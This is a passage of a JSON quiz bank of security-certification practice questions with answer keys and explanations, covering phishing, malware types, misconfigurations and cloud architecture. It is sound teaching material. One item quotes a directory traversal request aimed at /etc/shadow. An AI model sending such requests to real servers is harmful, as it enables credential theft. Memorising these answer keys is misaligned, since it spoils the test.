    "SVG files are signed by the sender, so browsers trust their content"
   ],
   "a": 0,
   "e": "SVG images are written in XML and can include JavaScript and links, so a browser that opens one treats it much like a small web page and runs its script. A JPEG holds pixel data with no built-in way to run script, and SVG files carry no sender signature, so browsers give them no special trust.",
   "d": 2
  },
  {
   "id": 65,
   "t": "image-threat-vectors",
   "x": "Instead of a link, a phishing email contains a QR code and the text Scan to keep your mailbox active. The company's email gateway rewrites and checks every link in incoming mail. Why does the attacker use a QR code?",
   "o": [
    "QR codes can install apps on a phone without the user's approval",
    "QR codes hide the sender's real address from the email gateway",
    "The QR code runs a script on the workstation when the email opens",
    "The gateway may not decode it, and the user scans it on an unmanaged phone"
   ],
   "a": 3,
   "e": "A QR code is an image, so link scanning that works on text may not see the URL inside it, and scanning it moves the user to a phone that often lacks the company's security controls. QR codes do not install apps without the user's approval; a QR code only encodes data such as a link, which the user must choose to open.",
   "d": 2
  },
  {
   "id": 66,
   "t": "attachment-threat-vectors",
   "x": "A company's policy blocks macros in all Office files. A user opens an RTF attachment from an unknown sender, and malware starts running even though no prompt to enable content appears. What most likely happened?",
   "o": [
    "The RTF file held a macro that ran without asking the user first",
    "An embedded object exploited a flaw in the program that opened the file",
    "The RTF file turned the macro policy back on when it was opened",
    "The RTF file used its built-in scripting language to run a command"
   ],
   "a": 1,
   "e": "RTF documents can embed objects, and attackers craft those objects to exploit flaws in the software that renders them, so code runs with no macro prompt. RTF cannot store macros, so the RTF file held no macro that ran without asking, and a macro-blocking policy does not stop this attack; patching the office software does.",
   "d": 2
  },
  {
   "id": 67,
   "t": "attachment-threat-vectors",
   "x": "A user opens a PDF invoice from an unknown sender. Without any further clicks, the PDF reader crashes and malware begins running on the workstation. Which PDF feature did the attacker most likely abuse?",
   "o": [
    "A link in the PDF that leads to a fake sign-in page",
    "A digital signature that tells the reader to trust it",
    "JavaScript embedded in the PDF that runs when it opens",
    "A macro that the reader runs after the user enables it"
   ],
   "a": 2,
   "e": "PDFs can carry JavaScript that runs as the document opens, and attackers use it to exploit flaws in the reader, which is why many organizations turn off JavaScript in their PDF software. A link in the PDF that leads to a fake sign-in page needs the user to click and type credentials, and this user clicked nothing.",
   "d": 2
  },
  {
   "id": 68,
   "t": "attachment-threat-vectors",
   "x": "An email carries an HTML attachment, and the email gateway scans it and finds no malicious file. When the user opens it, script in the page builds a malicious ZIP file inside the browser and prompts the user to save it. Why did this attack get past the gateway?",
   "o": [
    "The gateway trusts HTML files because they are signed by the sender",
    "HTML attachments are encrypted end to end, so gateways cannot read them",
    "The payload was assembled on the endpoint, so the gateway never saw the file",
    "The ZIP file was too small to trigger the gateway's size-based scanning"
   ],
   "a": 2,
   "e": "This technique, called HTML smuggling, sends only script and encoded data, then builds the malicious file inside the browser on the user's computer, so the gateway never sees the finished payload. HTML attachments are not encrypted end to end; the gateway can read the page, but the page contains no file until the browser runs its script.",
   "d": 2
  },
  {
   "id": 69,
   "t": "hardware-vulnerabilities",
   "x": "The HVAC controllers in a company's headquarters still work well, but their manufacturer stopped releasing firmware fixes for that model last year. A researcher has now published a remote code execution flaw that affects the model. Which vulnerability type best describes the controllers?",
   "o": [
    "Rogue device",
    "Unsupported product",
    "Zero-day vulnerability",
    "Misconfiguration"
   ],
   "a": 1,
   "e": "The manufacturer no longer releases fixes for this model, so the controllers are an unsupported product and the published flaw will stay open until they are replaced or isolated. A zero-day vulnerability is one that attackers exploit before the vendor knows about it or can release a fix; here the vendor has stopped fixing the model altogether.",
   "d": 2
  },
  {
   "id": 70,
   "t": "operating-system-vulnerabilities",
   "x": "An operating system vendor publishes its monthly update, which corrects a remote code execution flaw in the file-sharing service. A company postpones the update on its file servers for six weeks, and working exploit code appears online eight days after the release. Why did postponing the update raise the company's risk?",
   "o": [
    "The vendor's advisory included working exploit code for the flaw",
    "Attackers can study a released fix to target servers still missing it",
    "The flaw became a zero-day vulnerability once the fix was released",
    "Releasing the fix exposed the vendor's source code to attackers"
   ],
   "a": 1,
   "e": "When a fix is published, attackers compare the old and new code to locate the flaw and write an exploit, so every week an update waits leaves a known, exploitable hole. A zero-day is a flaw with no fix available, so a published fix ends that status rather than creating it.",
   "d": 2
  },
  {
   "id": 71,
   "t": "misconfiguration-vulnerabilities",
   "x": "A port scan of a public web server that is meant to serve only HTTPS shows TCP ports 21, 23 and 443 open. The FTP and Telnet services were enabled by default when the server was built, and nobody uses them. Which action best reduces the server's attack surface?",
   "o": [
    "Move FTP and Telnet to nonstandard ports",
    "Log every FTP and Telnet connection attempt",
    "Require stronger passwords for FTP and Telnet",
    "Disable the FTP and Telnet services"
   ],
   "a": 3,
   "e": "Every listening service is a possible way in, so turning off the services the server does not need closes their ports and puts their flaws out of reach. Moving them to nonstandard ports only hides them from casual scans; a full port scan still finds them, and any weakness in them is still exposed.",
   "d": 2
  },
  {
   "id": 72,
   "t": "misconfiguration-vulnerabilities",
   "x": "A security researcher tells a company that he downloaded thousands of customer invoices from one of its cloud storage buckets without signing in. The bucket was created for a short project and never reviewed afterward. Which weakness allowed this access?",
   "o": [
    "A stolen access key for the company's cloud account",
    "A missing patch on the servers that host the bucket",
    "Bucket permissions that allow anonymous public reads",
    "A zero-day flaw in the provider's sign-in service"
   ],
   "a": 2,
   "e": "Object storage set to allow anonymous public reads gives its contents to anyone who finds the address, and attackers routinely scan for such buckets. A stolen access key would let someone act as the company, but the researcher never signed in; the bucket's own permissions let anyone read it.",
   "d": 2
  },
  {
   "id": 73,
   "t": "race-conditions",
   "x": "A gift card service checks a card's balance and then deducts the purchase amount in a separate step. Testers send two $80 purchases against a card holding $100 at the same instant, and both purchases are approved. Which vulnerability have the testers found?",
   "o": [
    "Replay of a previously captured purchase request",
    "An injection flaw in the balance check query",
    "A race condition between the balance check and the deduction",
    "A buffer overflow in the deduction routine"
   ],
   "a": 2,
   "e": "Both requests passed the balance check before either deduction was written, which is a time-of-check to time-of-use (TOCTOU) race condition. A replay attack resends traffic that an attacker captured earlier, but these were two new requests, and the flaw is the gap between checking the balance and using it.",
   "d": 2
  },
  {
   "id": 74,
   "t": "malicious-updates",
   "x": "Attackers break into a software vendor's build servers and insert a backdoor into the product before it is compiled. The vendor then signs the update and ships it through its normal channel, and customers' systems install it automatically. Why did the customers' signature checks fail to stop the attack?",
   "o": [
    "Automatic updates skip signature validation by default",
    "The update was signed with an expired certificate",
    "The malicious code was added before the vendor signed it",
    "The attackers signed the update with the vendor's public key"
   ],
   "a": 2,
   "e": "A digital signature proves that an update came from the vendor and has not changed since it was signed, so code inserted inside the vendor's build process gets signed as genuine. Signing requires the vendor's private key; a public key is published for anyone to use and can only verify signatures.",
   "d": 2
  },
  {
   "id": 75,
   "t": "cryptographic-attacks",
   "x": "A device's firmware updater accepts any file whose MD5 hash matches the value published on the vendor's site. A researcher shows that she can build two different firmware files, one harmless and one malicious, that produce the same MD5 hash. Which weakness does this demonstrate?",
   "o": [
    "The update connection can be downgraded to HTTP",
    "The hash algorithm is vulnerable to collisions",
    "The stored hashes were created without a salt",
    "The firmware is encrypted with a short key"
   ],
   "a": 1,
   "e": "A collision is two different inputs that produce the same hash, and MD5 collisions can be produced on ordinary computers, so a matching MD5 value no longer proves that a file is genuine. Salting protects stored password hashes against precomputed tables; it does nothing to stop someone from crafting two files with the same hash.",
   "d": 2
  },
  {
   "id": 76,
   "t": "identity-and-access-management-d2",
   "x": "Investigators find that an attacker signed in to the company VPN with the account of a contractor whose engagement ended five months earlier. The account was never disabled, and its password had not changed in two years. Which vulnerability did the attacker exploit?",
   "o": [
    "A zero-day flaw in the VPN software",
    "Stale credentials left active after offboarding",
    "A rogue device on the internal network",
    "Shadow IT run by the contractor's team"
   ],
   "a": 1,
   "e": "Accounts that outlive the person's need for them are stale credentials, and attackers value them because no one notices when they are used; deprovisioning accounts at offboarding closes the gap. Nothing points to a software flaw such as a zero-day, because the attacker signed in with a valid account that should no longer have existed.",
   "d": 2
  },
  {
   "id": 77,
   "t": "identity-and-access-management-d2",
   "x": "A company uses single sign-on, and its identity provider issues the signed tokens that 40 cloud applications accept for sign-in. Why does the security team rank the identity provider among its most critical attack surfaces?",
   "o": [
    "It holds the private keys of every connected application",
    "Its tokens let users skip each application's authorization checks",
    "Each connected application keeps a copy of every user's password",
    "Control of it can grant access to every application that trusts it"
   ],
   "a": 3,
   "e": "With single sign-on and federation, each application accepts whatever the identity provider asserts, so an attacker who controls the provider or its signing key can sign in anywhere it is trusted. The applications never receive users' passwords; they rely on the provider's signed tokens, which is why the provider itself becomes the high-value target.",
   "d": 2
  },
  {
   "id": 78,
   "t": "common-threat-vectors",
   "x": "A routine wireless scan at a branch office finds an access point broadcasting an open network called Guest-Fast. IT did not install it, and a trace shows it is plugged into a network jack in a conference room. What is the main risk this device creates?",
   "o": [
    "Anyone in range can reach the internal network without credentials",
    "It interferes with the signal of the authorized access points",
    "Nearby devices can decrypt traffic on the authorized network",
    "It reveals the authorized network's passphrase to anyone in range"
   ],
   "a": 0,
   "e": "A rogue access point is an unauthorized device attached to the internal network, and an open one lets anyone nearby connect behind the firewall without signing in. It may add some radio interference, but the serious problem is the unauthenticated path it opens to internal systems.",
   "d": 2
  },
  {
   "id": 79,
   "t": "securing-wireless-and-mobile-d2",
   "x": "Infusion pumps on a hospital ward send readings to nurses' tablets over Bluetooth Low Energy. An assessment finds that the pumps accept pairing requests from any nearby device without a PIN or confirmation. Which statement best describes the risk?",
   "o": [
    "Attackers anywhere on the internet could pair with the pumps",
    "Anyone within radio range could pair with a pump and access it",
    "Pairing requests could expose the hospital's Wi-Fi passphrase",
    "The short range of the link prevents unauthorized access"
   ],
   "a": 1,
   "e": "Low-power wireless links have a short range, but anyone close enough, such as a visitor in a waiting room, can still connect when devices accept pairing without confirmation, so pairing should require a PIN or other approval. Short range limits who can attempt an attack; it does not stop an attacker who is nearby.",
   "d": 2
  },
  {
   "id": 80,
   "t": "threat-actors",
   "x": "A marketing team signs up for an online file-sharing service using a manager's corporate credit card and uploads customer lists so an outside agency can reach them. IT learns of the service months later during an expense audit. Which attack surface does this create?",
   "o": [
    "Rogue device",
    "Unsupported product",
    "Shadow IT",
    "Stale credentials"
   ],
   "a": 2,
   "e": "Shadow IT is technology that a team adopts without IT's knowledge or approval, so it skips security review, change control and monitoring, and here it holds customer data that no one is protecting. A rogue device is unauthorized hardware attached to the network; nothing physical was added here, only an unapproved cloud service.",
   "d": 2
  },
  {
   "id": 81,
   "t": "viruses-and-worms",
   "x": "After a user clicks a link in an email, EDR shows the browser starting PowerShell, which downloads a script and runs it entirely in memory. A new registry autostart entry repeats the same PowerShell command at each boot, and a full antivirus scan of the drive finds no malicious files. What does this activity indicate?",
   "o": [
    "Worm",
    "Fileless malware",
    "Rootkit",
    "Logic bomb"
   ],
   "a": 1,
   "e": "Fileless malware runs in memory through built-in tools such as PowerShell and writes no program file to disk, so file-based scans find nothing, and a registry autostart entry lets it start again after a reboot. A rootkit hides by modifying the operating system, often the kernel, which is a different technique from avoiding the file system.",
   "d": 2
  },
  {
   "id": 82,
   "t": "other-malware-types",
   "x": "Two weeks after a database administrator is dismissed, the payroll tables are deleted overnight. Investigators find a scheduled job the administrator created that checked each night whether his account still existed and ran a delete command once the account was removed. What did the administrator plant?",
   "o": [
    "Logic bomb",
    "Trojan",
    "Worm",
    "Rootkit"
   ],
   "a": 0,
   "e": "A logic bomb lies dormant until a trigger condition occurs, here the removal of its author's account, and then runs its payload. A Trojan is malware disguised as legitimate software that a user chooses to install, while this was code an insider placed directly on the system to wait for a condition.",
   "d": 2
  },
  {
   "id": 83,
   "t": "an-overview-of-malware",
   "x": "An employee installs a free PDF editor from a download site, and the editor works as advertised. Days later, EDR reports that the installer also added a remote access tool that contacts an external host every few minutes. No other computers show the tool. Which malware type does this describe?",
   "o": [
    "Trojan",
    "Virus",
    "Logic bomb",
    "Worm"
   ],
   "a": 0,
   "e": "A Trojan poses as legitimate software that the user chooses to install, while it carries a hidden payload such as a remote access tool. A worm spreads across the network on its own, but this software stayed on the one computer where the employee installed it.",
   "d": 2
  },
  {
   "id": 84,
   "t": "physical-attacks",
   "x": "On Monday morning, staff at a branch office find pry marks on a rear fire exit door and a drilled-out lock on the server closet. The badge system shows no one badging in between Friday evening and Monday morning. Which physical attack do these indicators point to?",
   "o": [
    "Shoulder surfing",
    "Forced entry",
    "Tailgating",
    "Skimming"
   ],
   "a": 1,
   "e": "Forced entry means breaking through physical barriers such as doors, windows or locks, and pry marks and a drilled lock are its direct evidence. Tailgating is following an authorized person through a controlled door, which would have needed someone to badge in, and the logs show that no one did.",
   "d": 2
  },
  {
   "id": 85,
   "t": "on-path-attacks",
   "x": "Users on one office subnet start seeing certificate warnings when they browse. A packet capture shows a single workstation sending a stream of unsolicited ARP replies that pair the default gateway's IP address with that workstation's MAC address. Which attack is under way?",
   "o": [
    "Replay of captured gateway traffic",
    "On-path attack by spoofing the gateway",
    "Distributed denial-of-service attack",
    "DNS cache poisoning on the local resolver"
   ],
   "a": 1,
   "e": "Forged ARP replies make other hosts send gateway traffic to the attacker's MAC address, which places the attacker on the path between users and the network, and the certificate warnings appear when it tries to intercept HTTPS sessions. DNS cache poisoning changes the IP address returned for a name, but these forged messages change the MAC address mapped to an IP address on the local subnet.",
   "d": 2
  },
  {
   "id": 86,
   "t": "cryptographic-attacks",
   "x": "On a coffee shop's Wi-Fi network, a user types a credit union's web address without https. The page loads over plain HTTP with no warning, while a nearby laptop relays the user's traffic and keeps its own HTTPS session with the credit union. Which attack is this?",
   "o": [
    "Password spraying",
    "Protocol downgrade",
    "Session replay",
    "DNS cache poisoning"
   ],
   "a": 1,
   "e": "Stripping HTTPS so the victim talks plain HTTP while the attacker holds the encrypted session with the real site is a protocol downgrade, and it exposes everything the user sends, including credentials. DNS cache poisoning would send the user to a different server's address; here the user reaches the real site through a relay that removed the encryption.",
   "d": 2
  },
  {
   "id": 87,
   "t": "dns-attacks",
   "x": "Customers in several countries report that a company's website now shows a fake sign-in page. The company's web servers are unchanged, public lookups of its domain return an IP address the company does not own, and the account used to manage the domain shows a recent sign-in from an unfamiliar location. What is the most likely cause?",
   "o": [
    "An attacker took over the domain registration and changed its DNS records",
    "An attacker poisoned the ARP caches on the web server subnet",
    "A botnet overloaded the web servers with a denial-of-service attack",
    "Malware changed the hosts file entry for the domain on each customer's computer"
   ],
   "a": 0,
   "e": "Changing a domain's DNS records at the registrar redirects every visitor at once while the company's own servers stay untouched, and the unfamiliar sign-in points to a stolen registrar account. A modified hosts file affects only the one computer it is on, so it cannot explain customers in many countries seeing the same fake page.",
   "d": 2
  },
  {
   "id": 88,
   "t": "phishing",
   "x": "An accounts payable clerk receives a call that caller ID shows as coming from the company's bank. The caller says a large outgoing transfer looks fraudulent and asks the clerk to confirm the company's online banking username and password so it can be stopped. Which attack is this?",
   "o": [
    "Vishing",
    "Smishing",
    "Whaling",
    "Quishing"
   ],
   "a": 0,
   "e": "Vishing is phishing by voice call, often with a spoofed caller ID that makes the call appear to come from a trusted organization such as a bank. Whaling targets senior executives, and the target here is an accounts payable clerk; smishing would arrive as a text message rather than a call.",
   "d": 2
  },
  {
   "id": 89,
   "t": "impersonation-d2",
   "x": "A man in a copier service uniform tells a receptionist that the office manager reported a paper jam and asks to be shown to the print room, which is next to the server closet. No service ticket exists, and the office manager is on vacation this week. Which social engineering technique is he using?",
   "o": [
    "Tailgating",
    "Shoulder surfing",
    "Impersonation",
    "Whaling"
   ],
   "a": 2,
   "e": "Impersonation means posing as someone the target has reason to trust, here a service technician with a plausible job to do inside. Tailgating is following an authorized person through a secured door without permission, while this man openly asks to be let in under a false identity.",
   "d": 2
  },
  {
   "id": 90,
   "t": "indicators-of-compromise",
   "x": "The identity platform records a successful sign-in to a sales manager's account from Chicago at 09:02 and another from Singapore at 09:40, each with the correct password on a different device. The manager is at her desk in Chicago. Which indicator of compromise does this show?",
   "o": [
    "Excessive resource consumption",
    "Impossible travel",
    "Log manipulation",
    "Account lockout"
   ],
   "a": 1,
   "e": "No one can travel from Chicago to Singapore in 38 minutes, so successful sign-ins from both places in that time show that someone else holds the manager's password. Account lockout comes from repeated failed sign-ins, and both of these sign-ins succeeded.",
   "d": 2
  },
  {
   "id": 91,
   "t": "indicators-of-compromise",
   "x": "While examining a compromised server, an analyst sees that its security log has no entries between 01:10 and 03:45 on the night of the intrusion. The server ran normally all night and logs security events every few seconds at other times. What does this gap most likely indicate?",
   "o": [
    "An attacker removed records to hide activity",
    "The server restarted for scheduled updates",
    "The server's clock drifted during the night",
    "The log rotated and was archived on schedule"
   ],
   "a": 0,
   "e": "A hole in a log covering a period when the system was running is a classic sign of log manipulation, because attackers delete the entries that record what they did. Scheduled log rotation moves entries into an archive file; it does not leave a gap in the record while the system keeps working.",
   "d": 2
  },
  {
   "id": 92,
   "t": "indicators-of-compromise",
   "x": "A file server that normally sends about 2 GB a day to the internet sends 180 GB between 02:00 and 04:00 to a single address in a cloud hosting range. No backups, updates or replication jobs run at that hour. What does this most likely indicate?",
   "o": [
    "A worm on the server is scanning internal hosts",
    "The server is downloading a large update",
    "Data is being exfiltrated from the server",
    "The server is the target of a DDoS attack"
   ],
   "a": 2,
   "e": "A large, unexplained outbound transfer at an unusual hour to an outside host is excessive resource consumption that points to data exfiltration. A DDoS attack floods its target with inbound traffic, but this server is sending data out, not receiving it.",
   "d": 2
  },
  {
   "id": 93,
   "t": "application-attacks",
   "x": "A web server's access log shows dozens of requests such as /download?file=../../../../etc/shadow from one external address, and several of them returned HTTP 200 responses. Which attack do these entries indicate?",
   "o": [
    "Request forgery",
    "Buffer overflow",
    "Directory traversal",
    "Injection"
   ],
   "a": 2,
   "e": "Sequences of ../ move up out of the web application's folder toward system files, which is directory traversal, and the 200 responses suggest that some requests succeeded. Injection inserts commands or query syntax that the application then runs, while these requests only change a file path.",
   "d": 2
  },
  {
   "id": 94,
   "t": "application-attacks",
   "x": "A customer stays signed in to an online store while reading a forum in another tab. A forum post contains a hidden image whose address is the store's change-email link with an attacker's address in it, and the email on the customer's store account changes without any action on their part. Which attack is this?",
   "o": [
    "Privilege escalation",
    "Session replay",
    "Cross-site request forgery",
    "Directory traversal"
   ],
   "a": 2,
   "e": "The forum page made the customer's own browser send a request to the store, and the browser attached the store's session cookie, so the store accepted it as genuine; this is cross-site request forgery. A session replay reuses session data that an attacker captured, but the attacker here never saw the customer's session.",
   "d": 2
  },
  {
   "id": 95,
   "t": "application-attacks",
   "x": "A company directory search page inserts whatever the user types into the name field directly into an LDAP filter. A tester enters a name made of closing parentheses and filter operators, and the page returns every account in the directory, including service accounts the search normally hides. Which attack has the tester demonstrated?",
   "o": [
    "Buffer overflow",
    "Replay",
    "Injection",
    "Directory traversal"
   ],
   "a": 2,
   "e": "The input changed the structure of the LDAP query itself instead of being treated as data, which is injection, and validating and escaping input prevents it. Directory traversal uses sequences such as ../ to reach files outside a web server's folders and has nothing to do with queries against a directory service.",
   "d": 2
  },
  {
   "id": 96,
   "t": "password-attacks",
   "x": "Over three hours, the sign-in logs show one attempt against each of 600 user accounts, all from a small range of IP addresses and spaced to stay under the lockout threshold. Most attempts fail, but a handful succeed. Which attack is this?",
   "o": [
    "Password spraying",
    "Replay attack",
    "Offline password cracking",
    "Brute force attack"
   ],
   "a": 0,
   "e": "Password spraying tries one or two common passwords against many accounts, so no single account collects enough failures to lock. A brute force attack against one account makes many guesses in a row and would trip the lockout threshold quickly.",
   "d": 2
  },
  {
   "id": 97,
   "t": "cloud-infrastructures",
   "x": "A company moves its order-processing servers from its own data center to virtual machines rented from an infrastructure as a service provider. An audit later finds that the guest operating systems are six months behind on security patches. Under the cloud responsibility matrix, who is responsible for patching them?",
   "o": [
    "The provider, because it owns and maintains the physical hosts",
    "The company and the provider equally, because every layer is shared",
    "The provider, because it runs the hypervisor beneath each VM",
    "The company, because the customer manages the OS in this model"
   ],
   "a": 3,
   "e": "In infrastructure as a service, the provider secures the facilities, physical hosts and hypervisor, while the customer installs, patches and hardens the operating systems and everything above them. Owning the physical hosts makes the provider responsible for that layer only; the operating system becomes the provider's job in PaaS and SaaS, not in IaaS.",
   "d": 3
  },
  {
   "id": 98,
   "t": "cloud-infrastructures",
   "x": "An incident review finds that a company's production and staging cloud environments drifted apart because engineers changed firewall settings by hand in the provider's console. The company wants every environment built from the same reviewed definitions kept under version control. Which approach should it adopt?",
   "o": [
    "Multicloud deployment",
    "Serverless architecture",
    "Infrastructure as code",
    "Microservices"
   ],
   "a": 2,
   "e": "Infrastructure as code describes servers, networks and firewall rules in files that are reviewed, versioned and deployed the same way every time, which removes the drift that manual console changes create. Microservices split an application into independent services, but they do not control how the underlying infrastructure is configured.",
   "d": 3
  },
  {
   "id": 99,
   "t": "cloud-infrastructures",
   "x": "A retailer rewrites its photo-resizing feature as small functions that its cloud provider runs only when a customer uploads an image. The security team asks how this serverless design changes its own responsibilities. Which statement is most accurate?",
   "o": [
    "The provider becomes responsible for logic flaws in the function code",
    "The team must now patch the operating system under each function",
    "The provider runs the servers; the team secures the code and its permissions",
    "The team must install endpoint protection inside each function instance"
   ],
   "a": 2,
   "e": "In a serverless model the provider runs and patches the servers and operating systems, so the customer's security work shifts to the function code, its configuration and the permissions it is granted. The provider does not take on flaws in the customer's own code, so an injection bug in a function remains the retailer's to find and fix.",
   "d": 3
  },
  {
   "id": 100,
   "t": "cloud-infrastructures",
   "x": "A bank splits its monolithic online banking application into separate services for sign-in, payments and statements, each running in its own cloud instance behind an API gateway. A serious flaw is later found in the statements service. Which security benefit does this architecture provide here?",
   "o": [
    "The API gateway removes the need for authentication between the services",
    "The flawed service can be isolated and patched without redeploying the others",
    "The API gateway hides the flawed service from attackers until it is fixed",
    "All services share one set of security controls, so one fix covers them all"
   ],
   "a": 1,
   "e": "Microservices are deployed independently, so a vulnerable service can be isolated, patched and redeployed while the rest of the application keeps running, and each service can carry its own security controls. An API gateway does not hide a flaw from attackers who send requests through it, and one shared set of controls describes the monolithic design the bank moved away from.",
   "d": 3
  },
  {
   "id": 101,
   "t": "network-infrastructure-concepts",
   "x": "A hosting provider separates its customers with VLANs on shared switches. A new government customer requires that no network device carrying its traffic be shared with any other customer, so that a configuration mistake on a shared switch cannot expose it. Which approach meets this requirement?",
   "o": [
    "An access control list on the shared switches",
    "Logical segmentation with a dedicated VLAN",
    "Physical segmentation with dedicated switches",
    "Host-based firewalls on each of its servers"
   ],
   "a": 2,
   "e": "Physical segmentation gives the customer its own switches, so its traffic never shares hardware with other customers and a mistake on another switch cannot reach it. A dedicated VLAN is logical segmentation on the same shared hardware, which is the arrangement the customer has ruled out.",
   "d": 3
  },
  {
   "id": 102,
   "t": "network-infrastructure-concepts",
   "x": "A power company's operational technology network controls its generating turbines, and a compromise could cause physical damage and long outages. The network has no business need to exchange data with any other network. Which design gives it the strongest protection from network-based attacks?",
   "o": [
    "An air gap",
    "A site-to-site VPN",
    "A screened subnet",
    "A VLAN with an access list"
   ],
   "a": 0,
   "e": "An air gap physically separates the OT network from every other network, so there is no network path for an attacker to use, which suits systems that never need to exchange data. A dedicated VLAN with an access list is logical segmentation on shared hardware, so a misconfiguration or a compromised switch could still open a path.",
   "d": 3
  },
  {
   "id": 103,
   "t": "other-infrastructure-concepts",
   "x": "A defense contractor wants to inspect every server, decide exactly when each change is made and keep all hardware inside its own buildings, so it plans to keep a new system on-premises rather than use a cloud provider. Which trade-off comes with this choice?",
   "o": [
    "Lower upfront cost than a comparable cloud service",
    "Full responsibility for the staff, hardware and facilities that secure it",
    "Faster scaling than a cloud service when demand suddenly grows",
    "Physical security of the servers handled by the hardware vendor"
   ],
   "a": 1,
   "e": "On-premises infrastructure gives an organization full control over its systems and changes, but it must supply the people, equipment and data center space to secure them. It usually costs more up front and scales more slowly than a cloud service, because new capacity has to be bought and installed.",
   "d": 3
  },
  {
   "id": 104,
   "t": "other-infrastructure-concepts",
   "x": "A company consolidates twelve physical servers, each with its own operating system, onto one hypervisor host as twelve virtual machines. Which security task still applies to each of the twelve systems after the move?",
   "o": [
    "Replacing endpoint protection with hypervisor snapshots",
    "Patching only the hypervisor, which updates every guest",
    "Patching and hardening each guest operating system",
    "Relying on the hypervisor in place of host-based firewalls"
   ],
   "a": 2,
   "e": "Each virtual machine runs its own guest operating system, so every guest still needs its own patches, hardening and endpoint controls in addition to a secured hypervisor. Patching only the hypervisor protects the virtualization layer but leaves the vulnerabilities in each guest operating system untouched.",
   "d": 3
  },
  {
   "id": 105,
   "t": "other-infrastructure-concepts",
   "x": "A hotel installs internet-connected thermostats, door sensors and smart lighting in every guest room. The vendor releases firmware updates rarely, and the devices accept only a short PIN for administration. Which design choice best limits the risk these devices pose to the hotel's business systems?",
   "o": [
    "Require a longer PIN on every device",
    "Place the devices on an isolated network segment",
    "Install endpoint protection agents on the devices",
    "Scan the devices weekly for vulnerabilities"
   ],
   "a": 1,
   "e": "IoT devices often come from manufacturers with limited security expertise and receive few updates, so placing them on their own segment keeps an exploited device from reaching business systems. A longer PIN makes the administration page harder to guess, but it does nothing about firmware flaws the vendor never patches, and one exploited device could still reach the business network.",
   "d": 3
  },
  {
   "id": 106,
   "t": "other-infrastructure-concepts",
   "x": "A small company's single firewall is a single point of failure. A consultant proposes a second firewall that takes over automatically, which would double hardware and support costs. The company's only internet-facing service is a brochure website that could be offline for a day without serious harm. Which decision is most reasonable?",
   "o": [
    "Accept the downtime risk, since the added cost outweighs the impact",
    "Add the second firewall, since perimeter devices need high availability",
    "Keep a spare firewall on a shelf, which gives the same uptime for less",
    "Load balance the website, which removes the need for a firewall pair"
   ],
   "a": 0,
   "e": "High availability adds cost for extra hardware, licensing and support, so an organization weighs that cost against the impact of downtime and can accept the risk for a low-impact service such as this one. A spare firewall kept on a shelf is redundancy rather than high availability, because someone must install and configure it before traffic flows again.",
   "d": 3
  },
  {
   "id": 107,
   "t": "states-of-data",
   "x": "A company based in one country plans to move its customer records to a cloud region in another country because storage there costs less. Its legal team raises a concern about the move. What is the most likely concern?",
   "o": [
    "The provider takes legal ownership of records stored in that country",
    "The provider's responsibility matrix no longer covers the records",
    "The records become subject to the laws of the country where they are stored",
    "The records can no longer be encrypted at rest by the cloud provider"
   ],
   "a": 2,
   "e": "Data sovereignty means data is subject to the laws of the country where it is stored, so that country's regulations and court orders can reach the records, and some laws restrict where certain data may be kept. Hosting data with a provider does not transfer ownership; the company remains the data owner wherever the records are stored.",
   "d": 3
  },
  {
   "id": 108,
   "t": "infrastructure-considerations",
   "x": "A ticketing site grows from four web servers to forty during a major concert sale, then shrinks back afterward. A review finds that the added servers never sent logs to the SIEM and were missing the endpoint agent. What does this show about scalability as an architecture consideration?",
   "o": [
    "Scaling out weakens security, so capacity should stay fixed",
    "Security controls must extend to every resource that is added",
    "Short-lived servers do not need monitoring or endpoint agents",
    "Added servers inherit their controls from the load balancer"
   ],
   "a": 1,
   "e": "Scalability lets an application grow to meet demand, but security tools such as log forwarding and endpoint protection must be extended to each new resource, ideally as part of the same automated build. Servers do not inherit endpoint agents or log settings from the load balancer in front of them; each instance needs its own configuration.",
   "d": 3
  },
  {
   "id": 109,
   "t": "secure-infrastructures",
   "x": "A company's public web servers sit in a screened subnet. A new application needs a database of customer orders, which the web servers will query. Where should the database server be placed?",
   "o": [
    "In the screened subnet beside the web servers",
    "On the internet side of the perimeter firewall",
    "In an internal zone that accepts queries from the web servers",
    "In the zone that holds the employee workstations"
   ],
   "a": 2,
   "e": "Security zones group systems by trust, and a database of customer orders belongs in an internal zone where firewall rules let only the web servers reach it. Placing it in the screened subnet would expose it to the same internet-facing risk as the web servers, leaving the data one compromised server or misconfigured rule away from outsiders.",
   "d": 3
  },
  {
   "id": 110,
   "t": "secure-infrastructures",
   "x": "A company wants partners to send it large files. One design opens a new inbound port on the perimeter firewall to an internal file server. The other has partners upload through an existing HTTPS portal that already faces the internet and is hardened and monitored. Why does the security team prefer the portal design?",
   "o": [
    "It encrypts the files at rest on the internal file server",
    "It places the file server in the partners' security zone",
    "It adds no new entry point to the attack surface",
    "It removes the need to authenticate partner uploads"
   ],
   "a": 2,
   "e": "The attack surface is the sum of the ways an attacker can reach a system, and reusing a portal that is already hardened and monitored avoids opening another inbound path that must be secured and watched. HTTPS protects files while they travel, not after they are stored, so it does not provide encryption at rest on the server.",
   "d": 3
  },
  {
   "id": 111,
   "t": "secure-infrastructures",
   "x": "A company leases two floors of a shared office building, and the network cable between its floors runs through a riser closet that other tenants' contractors can open. The company cannot control access to the closet. Which measure protects the confidentiality of data on that link if someone taps the cable?",
   "o": [
    "Encrypt the traffic sent across the link",
    "Assign the link to a dedicated VLAN",
    "Run a second cable as a redundant path",
    "Enable MAC filtering on the switch ports"
   ],
   "a": 0,
   "e": "A tap copies traffic straight off the cable, so encrypting the data, for example with an IPsec tunnel between the floors or application-level encryption, keeps captured traffic unreadable. A dedicated VLAN separates traffic logically on the switches, but frames read from a tapped cable are still in plain text.",
   "d": 3
  },
  {
   "id": 112,
   "t": "firewall-types-d3",
   "x": "An online store must meet a payment card requirement to protect its checkout application from SQL injection and cross-site scripting. Its perimeter firewall already filters traffic by port. What should the company add, and where?",
   "o": [
    "A web application firewall in front of the checkout servers",
    "An access control list on the core switch near the database",
    "A web application firewall in front of employee workstations",
    "A second port-based firewall in front of the checkout servers"
   ],
   "a": 0,
   "e": "A web application firewall inspects HTTP and HTTPS input and blocks malicious requests such as SQL injection before they reach the application, so it belongs directly in front of the checkout servers, and PCI DSS can require one for payment applications. A second port-based firewall would see the same permitted HTTPS port as the first and would not inspect what the requests contain.",
   "d": 3
  },
  {
   "id": 113,
   "t": "network-appliances",
   "x": "A company's load balancer terminates TLS for its web farm and forwards decrypted requests to the web servers. The security team wants a network sensor that can read the content of client requests without decrypting anything itself. Where should the sensor collect traffic?",
   "o": [
